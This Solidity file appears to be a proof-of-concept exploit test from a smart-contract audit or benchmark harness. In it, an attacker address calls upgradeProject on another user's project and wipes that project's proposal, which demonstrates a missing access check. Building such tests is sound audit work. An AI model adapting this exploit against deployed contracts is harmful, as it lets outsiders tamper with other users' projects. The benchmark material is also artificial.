// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L10_r1 is ExhibitHarness {
    address internal victim = address(0xB0B);
    address internal attacker = address(0xA77AC4);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project-l10");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal not set before attack");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal not reset by unauthorized upgradeProject");
    }
}
